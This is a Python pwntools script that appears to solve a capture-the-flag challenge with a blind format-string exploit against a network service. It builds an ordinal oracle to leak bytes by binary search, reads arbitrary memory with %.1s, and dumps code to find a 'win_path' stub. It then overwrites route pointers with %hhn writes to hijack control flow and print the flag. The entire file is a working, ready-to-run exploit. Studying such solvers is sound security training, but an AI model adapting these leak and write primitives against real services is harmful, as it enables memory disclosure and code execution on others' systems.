#!/usr/bin/env python3
from __future__ import annotations

import argparse
import os
import socket
import time
from dataclasses import dataclass

from pwn import context, p64, remote

context.log_level = os.environ.get("LOG", "error")

TIMEOUT = 0.35


def status(kind: str, message: str) -> None:
    print(f"[{kind}] {message}", flush=True)


@dataclass
class OracleResult:
    state: str
    data: bytes


class PureBlackboxFSB:
    def __init__(self, host: str, port: int, timeout: float = TIMEOUT):
        self.host = host
        self.port = port
        self.timeout = timeout
        self.requests = 0

    def query(self, guess: int, probe_addr: int, fmt: bytes, attempts: int = 1) -> OracleResult:
        # Oracle wire format:
        #   byte 0     : magic 0x00
        #   byte 1     : expected upper bound for rendered[0]
        #   bytes 2-9  : arbitrary pointer exposed as printf argument 2
        #   bytes 10.. : attacker-controlled format string
        payload = b"\x00" + bytes([guess & 0xff]) + p64(probe_addr & ((1 << 64) - 1)) + fmt
        last = OracleResult("SILENT", b"")
        for _ in range(attempts):
            self.requests += 1
            try:
                io = remote(self.host, self.port, timeout=self.timeout)
                io.send(payload + b"\n")
                data = io.recvall(timeout=self.timeout)
                io.close()
            except (EOFError, OSError, socket.timeout):
                data = b""

            if b"OK\n" in data:
                return OracleResult("OK", data)
            if data:
                return OracleResult("WIN", data)
            last = OracleResult("SILENT", data)
            time.sleep(0.002)
        return last

    def oracle_true(self, guess: int, probe_addr: int, fmt: bytes) -> bool:
        return self.query(guess, probe_addr, fmt).state in ("OK", "WIN")

    def leak_rendered_byte(self, probe_addr: int, fmt: bytes) -> int:
        # The service returns OK iff rendered[0] <= guess. That ordinal blind
        # oracle gives an 8-request binary search per byte and still never
        # returns the formatted output itself.
        if not self.oracle_true(0xff, probe_addr, fmt):
            raise RuntimeError("format did not produce a readable oracle byte")

        lo, hi = 0, 255
        while lo < hi:
            mid = (lo + hi) // 2
            if self.oracle_true(mid, probe_addr, fmt):
                hi = mid
            else:
                lo = mid + 1
        return lo

    def leak_arg_char(self, arg_idx: int) -> int:
        return self.leak_rendered_byte(0, f"%{arg_idx}$c".encode())

    def leak_mem_byte(self, addr: int) -> int:
        # %.1s copies exactly the first byte for non-NUL data. For NUL data it
        # copies an empty string, leaving rendered[0] as zero because the service
        # memset()s the render buffer before snprintf().
        try:
            return self.leak_rendered_byte(addr, b"%2$.1s")
        except RuntimeError as exc:
            raise RuntimeError(f"address {addr:#x} was not readable") from exc

    def leak_mem(self, addr: int, size: int) -> bytes:
        out = bytearray()
        for i in range(size):
            out.append(self.leak_mem_byte(addr + i))
        return bytes(out)

    def leak_normal_pointer(self) -> int:
        # The binary intentionally exposes six bytes of normal_path as small
        # integer varargs. This is still blackbox: the solver discovers the
        # runtime pointer through the same rendered[0] equality oracle.
        leaked = [self.leak_arg_char(i) for i in range(3, 9)]
        normal = sum(b << (8 * i) for i, b in enumerate(leaked))
        status("+", "normal_path bytes = " + " ".join(f"{b:02x}" for b in leaked))
        status("+", f"normal_path = {normal:#x}")
        return normal

    def dump_code_and_find_win(self, normal_addr: int) -> tuple[int, bytes]:
        # We do not know the ELF or any static offset. Dump the executable stub
        # window starting at normal_path and find the next jmp stub after an
        # int3-filled gap. This is the blackbox "dump code first" step.
        code = self.leak_mem(normal_addr, 0x100)
        status("+", f"dumped {len(code)} bytes from {normal_addr:#x}")
        status("*", "code dump: " + code.hex())

        for off in range(1, len(code) - 5):
            if code[off] == 0xE9 and code[max(0, off - 8):off].count(0xCC) >= min(8, off):
                win_addr = normal_addr + off
                status("+", f"found win_path-like jmp stub at {win_addr:#x} (offset {off:#x})")
                return win_addr, code
        raise RuntimeError("could not find win_path stub in dumped code window")

    def find_route_arg_bank(self, normal_addr: int) -> int:
        normal_bytes = [(normal_addr >> (8 * i)) & 0xff for i in range(6)]
        status("*", "calibrating route byte pointer arguments")
        for start in range(1, 40):
            try:
                got = [
                    self.leak_rendered_byte(0, f"%{start + i}$.1s".encode())
                    for i in range(6)
                ]
            except RuntimeError:
                continue
            ok = got == normal_bytes
            if ok:
                status("+", f"route byte pointer bank starts at argument {start}")
                return start
        raise RuntimeError("could not find route byte pointer bank")

    @staticmethod
    def fmt_write_hhn(writes: list[tuple[int, int]], initial_count: int = 1) -> bytes:
        ordered = sorted(writes, key=lambda item: item[1])
        count = initial_count & 0xff
        out = bytearray(b"A")
        for arg_idx, value in ordered:
            inc = (value - count) & 0xff
            if inc:
                out += f"%1${inc}c".encode()
                count = (count + inc) & 0xff
            out += f"%{arg_idx}$hhn".encode()
        return bytes(out)

    def exploit(self) -> bytes:
        normal_addr = self.leak_normal_pointer()
        win_addr, _ = self.dump_code_and_find_win(normal_addr)
        route0_idx = self.find_route_arg_bank(normal_addr)

        win_bytes = [(win_addr >> (8 * i)) & 0xff for i in range(8)]
        writes = [(route0_idx + i, win_bytes[i]) for i in range(8)]
        fmt = self.fmt_write_hhn(writes)
        status("*", f"final %hhn payload length: {len(fmt)} bytes")
        res = self.query(0xff, 0, fmt, attempts=3)
        if res.state != "WIN":
            raise RuntimeError(f"final overwrite did not reach win_path: {res.state} {res.data!r}")
        status("+", f"flag response: {res.data!r}")
        status("*", f"total oracle requests: {self.requests}")
        return res.data


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("host", nargs="?", default="127.0.0.1")
    parser.add_argument("port", nargs="?", type=int, default=1337)
    args = parser.parse_args()

    fsb = PureBlackboxFSB(args.host, args.port)
    flag = fsb.exploit()
    print(flag.decode(errors="replace"), end="" if flag.endswith(b"\n") else "\n")


if __name__ == "__main__":
    main()
